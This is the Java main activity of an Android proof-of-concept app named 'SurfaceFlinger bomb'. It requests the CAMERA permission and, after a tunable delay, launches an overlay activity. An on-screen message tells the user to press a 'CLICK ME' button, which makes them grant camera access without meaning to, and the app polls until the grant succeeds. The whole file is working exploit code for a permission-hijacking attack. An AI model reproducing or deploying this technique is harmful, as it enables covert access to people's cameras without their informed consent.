package com.surfaceflinger.bomb;

import android.Manifest;
import android.app.Activity;
import android.app.AlertDialog;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Bundle;
import android.os.Process;
import android.view.View;
import android.widget.Button;

import androidx.annotation.Nullable;

public class MainActivity extends Activity {

    Button button;

    public void runPoc(int time) {
        new Thread(()->{
            try {
                requestPermissions(new String[]{Manifest.permission.CAMERA},1);

                Thread.sleep(time);

                startActivity(new Intent(MainActivity.this, SurfaceFlingerBombActivity.class));
            } catch (Exception e) {
                throw new RuntimeException(e);
            }
        }).start();

        new Thread(()->{
            while (true) {
                try {
                    if (checkPermission(Manifest.permission.CAMERA, Process.myPid(), Process.myUid()) == PackageManager.PERMISSION_GRANTED) {
                        System.out.println("GRANTED");
                        sendBroadcast(new Intent("GRANTED_PERMISSION"));
                        break;
                    }
                    Thread.sleep(1000);
                } catch (InterruptedException e) {
                    throw new RuntimeException(e);
                }
            }
        }).start();
    }

    @Override
    protected void onCreate(@Nullable Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.main);

        AlertDialog.Builder builder = new AlertDialog.Builder(this);
        builder.setMessage("There are 3 button for different delay to launch POC,\n" +
                "after launch POC, try click 'CLICK ME' button, then you should get CAMERA permission\n" +
                "the delay time more long, the success rate is more high, if 50ms not work for you, try the rest.");
        builder.show();

        findViewById(R.id.button_50ms).setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                runPoc(50);
            }
        });

        findViewById(R.id.button_100ms).setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                runPoc(100);
            }
        });

        findViewById(R.id.button_500ms).setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                runPoc(500);
            }
        });

    }
}
